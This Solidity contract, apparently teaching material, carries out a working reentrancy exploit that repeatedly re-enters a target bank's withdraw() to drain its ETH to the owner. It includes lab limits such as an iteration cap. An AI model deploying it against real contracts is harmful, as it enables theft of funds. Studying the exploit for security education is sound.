// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface IBank {
    function deposit() external payable;
    function withdraw() external;
    function getBalance() external view returns (uint256);
}

/**
 * @title ReentrancyAttacker
 * @notice EDUCATIONAL CONTRACT ONLY — Demonstrates a classic reentrancy exploit
 *         against `VulnerableBank` (and fails safely against `SecureBank`).
 *
 * @dev Includes lab safety controls:
 *      - Bound to a single immutable target bank set at deployment.
 *      - `receive()` only accepts callbacks from `targetBank`.
 *      - Recursion depth is bounded by `maxIterations` (capped at `MAX_ITERATIONS_CAP`).
 *      - Only `owner` can trigger attacks and recover lab funds via `withdrawLoot()`.
 */
contract ReentrancyAttacker {
    address public immutable owner;
    IBank public immutable targetBank;

    uint256 public constant MAX_ITERATIONS_CAP = 20;

    uint256 public attackAmount = 1 ether;
    uint256 public maxIterations = 5;

    uint256 private iterationCount;
    uint256 private activeDepositAmount;
    bool private attackActive;

    event AttackStarted(
        address indexed target,
        uint256 initialDeposit,
        uint256 targetInitialBalance
    );
    event ReentrancyStep(
        uint256 indexed iteration,
        uint256 amountReceived,
        uint256 targetRemainingBalance
    );
    event AttackCompleted(
        address indexed target,
        uint256 totalLootBalance,
        uint256 iterationsExecuted
    );
    event LootRecovered(address indexed owner, uint256 amount);

    modifier onlyOwner() {
        require(msg.sender == owner, "Only owner");
        _;
    }

    /**
     * @param _targetBank Address of the lab bank contract to target.
     */
    constructor(address _targetBank) {
        require(_targetBank != address(0), "Invalid target bank");
        owner = msg.sender;
        targetBank = IBank(_targetBank);
    }

    /**
     * @notice Configure the minimum/seed ETH amount required for `attack()`.
     */
    function setAttackAmount(uint256 _attackAmount) external onlyOwner {
        require(_attackAmount > 0, "Attack amount must be > 0");
        attackAmount = _attackAmount;
    }

    /**
     * @notice Configure the maximum number of recursive re-entry steps.
     * @param _maxIterations Must be between 1 and MAX_ITERATIONS_CAP (20).
     */
    function setMaxIterations(uint256 _maxIterations) external onlyOwner {
        require(
            _maxIterations >= 1 && _maxIterations <= MAX_ITERATIONS_CAP,
            "Iterations out of bounds"
        );
        maxIterations = _maxIterations;
    }

    /**
     * @notice Initiates the reentrancy attack by depositing ETH and immediately withdrawing.
     * @dev Requires `msg.value >= attackAmount` (default 1 ether).
     */
    function attack() external payable onlyOwner {
        require(msg.value >= attackAmount, "Insufficient ETH for attack");
        require(!attackActive, "Attack already in progress");

        iterationCount = 0;
        activeDepositAmount = msg.value;
        attackActive = true;

        emit AttackStarted(
            address(targetBank),
            msg.value,
            targetBank.getBalance()
        );

        // Step 1: Deposit ETH into the target bank so we have a valid balance.
        targetBank.deposit{value: msg.value}();

        // Step 2: Trigger withdraw(), which calls back into `receive()` below.
        targetBank.withdraw();

        attackActive = false;
        activeDepositAmount = 0;

        emit AttackCompleted(
            address(targetBank),
            address(this).balance,
            iterationCount
        );
    }

    /**
     * @notice Fallback invoked when `targetBank` sends ETH via `.call{value: ...}("")`.
     * @dev Safety check ensures only `targetBank` can trigger recursive withdrawals.
     */
    receive() external payable {
        require(msg.sender == address(targetBank), "Only target bank");

        if (
            attackActive &&
            iterationCount < maxIterations &&
            address(targetBank).balance >= activeDepositAmount
        ) {
            iterationCount += 1;
            emit ReentrancyStep(
                iterationCount,
                msg.value,
                address(targetBank).balance
            );
            targetBank.withdraw();
        }
    }

    /**
     * @notice Allows the lab owner to recover all ETH held by this attacker contract.
     */
    function withdrawLoot() external onlyOwner {
        uint256 balance = address(this).balance;
        require(balance > 0, "No loot to recover");

        (bool success, ) = payable(owner).call{value: balance}("");
        require(success, "Loot transfer failed");

        emit LootRecovered(owner, balance);
    }

    /**
     * @notice Returns the current ETH balance held by this attacker contract.
     */
    function getBalance() external view returns (uint256) {
        return address(this).balance;
    }
}
